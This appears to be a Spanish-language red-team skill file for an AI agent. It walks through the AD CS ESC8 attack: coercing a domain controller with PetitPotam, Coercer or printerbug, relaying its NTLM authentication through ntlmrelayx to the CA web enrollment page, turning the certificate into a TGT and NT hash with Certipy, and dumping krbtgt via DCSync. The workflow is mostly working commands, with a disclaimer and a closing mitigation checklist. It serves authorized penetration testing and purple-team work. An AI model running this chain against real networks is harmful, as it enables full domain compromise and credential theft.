---
name: retransmision-ntlm-para-adcs-esc8
description: Utiliza ntlmrelayx.py de Impacket junto con una herramienta de coerción
  (PetitPotam, Coercer, printerbug) para retransmitir la autenticación NTLM desde un
  controlador de dominio coaccionado hacia el punto de enlace web HTTP de inscripción
  de AD CS (ESC8), obteniendo un certificado de DC utilizable mediante Certipy para
  PKINIT/DCSync. Úsese durante pruebas de penetración internas de AD o ejercicios de
  equipo púrpura cuando la inscripción web de AD CS carezca de Extended Protection for
  Authentication.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- retransmision-ntlm
- adcs
- esc8
- impacket
- certipy
- active-directory
- escalada-privilegios
nist_csf:
- DE.CM-01
mitre_attack:
- T1557.001
---
# Retransmisión NTLM para ADCS ESC8

> **Aviso legal:** Esta habilidad está destinada únicamente a pruebas de penetración autorizadas, ejercicios de *red team* y fines educativos. Coaccionar autenticaciones y retransmitir credenciales contra sistemas que no sean de su propiedad o sobre los que no cuente con autorización explícita por escrito es ilegal. Opere estrictamente dentro de unas reglas de compromiso firmadas; la coerción ESC8 puede afectar a controladores de dominio en producción.

## Resumen

ESC8 es una de las rutas de escalada en Active Directory Certificate Services (AD CS) catalogadas por SpecterOps en "Certified Pre-Owned". Abusa del **punto de enlace web HTTP de inscripción** de AD CS (`/certsrv/`), que de forma predeterminada admite autenticación NTLM y, de manera crítica, **no** aplica vinculación de canal HTTPS (*channel binding*) ni *Extended Protection for Authentication* (EPA). Dado que NTLM sobre HTTP en ese punto de enlace no está protegido, un atacante puede **coaccionar** a una cuenta de máquina privilegiada (normalmente un controlador de dominio) para que se autentique contra un host controlado por el atacante, y luego **retransmitir** esa autenticación NTLM a la página de inscripción web de la CA y solicitar un certificado **en nombre de la máquina coaccionada**.

Cuando la víctima retransmitida es un controlador de dominio, el atacante obtiene un certificado para la cuenta de máquina del DC (`DC01$`). Ese certificado puede utilizarse luego mediante Kerberos PKINIT para solicitar un TGT como el DC, recuperar el hash NT del DC y, en última instancia, realizar DCSync, logrando el compromiso total del dominio. Esto se mapea a la técnica MITRE ATT&CK **T1557.001 (Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay)**, extendida aquí a la retransmisión NTLM contra un servicio de inscripción HTTP.

La cadena de herramientas estándar es **`ntlmrelayx.py` de Impacket** (el motor de retransmisión, con el modo `--adcs`), una herramienta de coerción (**PetitPotam**, **Coercer**, **printerbug.py/dementor**) y **Certipy** para enumeración y para convertir el certificado capturado en un TGT / hash NT.

## Cuándo usar

- Durante una prueba de penetración interna de AD en la que esté presente AD CS con el rol HTTP Web Enrollment y no se aplique EPA.
- Cuando se disponga de un punto de apoyo (incluso una posición de red no autenticada con un vector de coerción) y se busque una ruta hacia Administrador del dominio mediante suplantación de certificados.
- Al validar que la organización haya mitigado ESC8 (EPA habilitado, inscripción HTTP deshabilitada, coerción RPC/EFSRPC parcheada).
- Durante ejercicios de equipo púrpura (*purple team*) para probar la detección de coerción + retransmisión + inscripción anómala de certificados.

## Prerrequisitos

- Una posición de red capaz de alcanzar el punto de enlace web de inscripción de la CA y un vector de coerción hacia el DC objetivo.
- El nombre de host de la CA y una plantilla inscribible que otorgue EKU de autenticación de cliente (p. ej., `DomainController`, `Machine`).
- Herramientas (instalar desde fuentes oficiales):

```bash
# Impacket (provides ntlmrelayx.py / impacket-ntlmrelayx)
pipx install impacket

# Certipy (AD CS enumeration + abuse)
pipx install certipy-ad

# Coercion tools
git clone https://github.com/topotam/PetitPotam.git
pipx install coercer            # https://github.com/p0dalirius/Coercer
# printerbug.py ships with Impacket examples (MS-RPRN)
```

## Objetivos

- Enumerar AD CS para confirmar un punto de enlace web de inscripción vulnerable a ESC8.
- Levantar `ntlmrelayx` en modo `--adcs` apuntando a la URL de inscripción de la CA.
- Coaccionar a un controlador de dominio para que se autentique hacia el retransmisor (PetitPotam/Coercer/printerbug).
- Capturar el certificado en base64 emitido para la cuenta de máquina del DC.
- Usar Certipy para convertir el certificado en un TGT y recuperar el hash NT del DC.
- Validar el compromiso del dominio (DCSync) y documentar las mitigaciones.

## Mapeo MITRE ATT&CK

| ID de técnica | Nombre | Táctica | Relevancia |
|---------------|--------|---------|------------|
| T1557.001 | Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay | Credential Access / Collection | La primitiva central de ESC8 retransmite autenticación NTLM coaccionada al punto de enlace HTTP de AD CS. |
| T1187 | Forced Authentication | Credential Access | PetitPotam/printerbug coaccionan al DC para que se autentique ante el atacante. |
| T1649 | Steal or Forge Authentication Certificates | Credential Access | El ataque produce un certificado para la cuenta de máquina del DC usado para PKINIT. |
| T1003.006 | OS Credential Dumping: DCSync | Credential Access | La identidad recuperada del DC permite ejecutar DCSync para el compromiso total del dominio. |

## Flujo de trabajo

### 1. Enumerar AD CS para ESC8

Utilice Certipy para encontrar plantillas habilitadas y vulnerables y confirmar un punto de enlace de inscripción web:

```bash
certipy find -u attacker@corp.local -p 'Password123!' -dc-ip 10.0.0.10 -vulnerable -enabled -stdout
```

Busque `ESC8` en la salida y anote la URL de inscripción web de la CA (p. ej., `http://ca01.corp.local/certsrv/certfnsh.asp`).

### 2. Iniciar la retransmisión NTLM en modo ADCS

Apunte `ntlmrelayx` al punto de enlace web de inscripción de la CA y solicite un certificado de la plantilla `DomainController`. `--adcs` habilita la retransmisión a AD CS; `-smb2support` acepta autenticación coaccionada SMB2:

```bash
impacket-ntlmrelayx \
  -t http://ca01.corp.local/certsrv/certfnsh.asp \
  -smb2support \
  --adcs \
  --template DomainController
```

Para retransmitir un servidor miembro o estación de trabajo en lugar de un DC, use `--template Machine` (o `User` para una cuenta de usuario).

### 3. Coaccionar al controlador de dominio para que se autentique

Provoque que el DC se autentique contra el listener de retransmisión usando una primitiva de coerción.

PetitPotam (MS-EFSRPC):

```bash
# python3 PetitPotam.py <listener/attacker IP> <target DC IP>
python3 PetitPotam.py -u attacker -p 'Password123!' -d corp.local 10.0.0.50 10.0.0.10
```

Coercer (coerción multiprotocolo):

```bash
coercer coerce -u attacker -p 'Password123!' -d corp.local -l 10.0.0.50 -t 10.0.0.10
```

printerbug.py (MS-RPRN, incluido con Impacket):

```bash
python3 printerbug.py corp.local/attacker:'Password123!'@10.0.0.10 10.0.0.50
```

### 4. Capturar el certificado emitido

Cuando el DC coaccionado se autentica, `ntlmrelayx` retransmite la sesión a la CA e imprime una salida similar a:

```
[*] Authenticating against http://ca01.corp.local as CORP/DC01$ SUCCEED
[*] GOT CERTIFICATE! ID 1337
[*] Base64 certificate of user DC01$:
MIIRXAIBAzCC...<snip>...
```

Guarde el blob PKCS#12 en base64 en un archivo `.pfx` (decodifíquelo; el certificado no tiene contraseña de exportación por defecto):

```bash
echo 'MIIRXAIBAzCC...<snip>...' | base64 -d > dc01.pfx
```

### 5. Convertir el certificado en un TGT y hash NT

Use Certipy para autenticarse con el certificado mediante PKINIT, obteniendo un TGT de Kerberos y el hash NT de la cuenta de máquina del DC:

```bash
certipy auth -pfx dc01.pfx -dc-ip 10.0.0.10
```

Certipy genera un TGT `.ccache` y el hash NT, p. ej. `[*] Got hash for 'dc01$@corp.local': aad3b435...:<NTHASH>`.

### 6. Aprovechar la identidad del DC (DCSync)

Con el hash/TGT de la cuenta de máquina del DC, ejecute DCSync para extraer credenciales del dominio (p. ej., `krbtgt`, Domain Admins) usando el TGT recuperado:

```bash
# Use the ccache TGT, then DCSync via secretsdump
export KRB5CCNAME=dc01.ccache
impacket-secretsdump -k -no-pass corp.local/'DC01$'@dc01.corp.local -just-dc-user krbtgt
```

### 7. Validar mitigaciones (lista de verificación defensiva)

Confirme que el entorno esté endurecido contra ESC8 después de las pruebas:

- Habilitar *Extended Protection for Authentication* (EPA) en el sitio IIS de inscripción web de AD CS y exigir HTTPS.
- Deshabilitar NTLM en el punto de enlace de inscripción de la CA; preferir el proxy de inscripción con EPA.
- Eliminar los servicios de rol HTTP Web Enrollment no utilizados siempre que sea posible.
- Parchear vectores de coerción (MS-EFSRPC/PetitPotam, MS-RPRN/printerbug) y restringir RPC.
- Monitorear autenticaciones forzadas e inscripciones anómalas de certificados de cuentas de máquina.

## Herramientas y recursos

| Herramienta | Propósito | Enlace |
|-------------|-----------|--------|
| Impacket ntlmrelayx | Motor de retransmisión NTLM con modo `--adcs` | https://github.com/fortra/impacket |
| Certipy | Enumeración de AD CS y abuso de certificados | https://github.com/ly4k/Certipy |
| PetitPotam | Coerción MS-EFSRPC | https://github.com/topotam/PetitPotam |
| Coercer | Coerción multiprotocolo | https://github.com/p0dalirius/Coercer |
| Certified Pre-Owned (SpecterOps) | Investigación original sobre abuso de AD CS | https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf |
| SpecterOps CoerceAndRelayNTLMToADCS | Referencia del vector ESC8 | https://bloodhound.specterops.io/resources/edges/coerce-and-relay-ntlm-to-adcs |

## Criterios de validación

- [ ] AD CS enumerado y punto de enlace de inscripción web vulnerable a ESC8 confirmado con `certipy find -vulnerable`.
- [ ] Listener `ntlmrelayx --adcs --template DomainController` ejecutándose contra la URL de la CA.
- [ ] Coerción (PetitPotam/Coercer/printerbug) activada contra el DC objetivo.
- [ ] Certificado en base64 para la cuenta de máquina del DC capturado y guardado como `.pfx`.
- [ ] Certificado convertido en un TGT y hash NT con `certipy auth`.
- [ ] Compromiso del dominio validado mediante DCSync (solo dentro del alcance).
- [ ] Mitigaciones de EPA/HTTPS y parches de coerción verificados y documentados.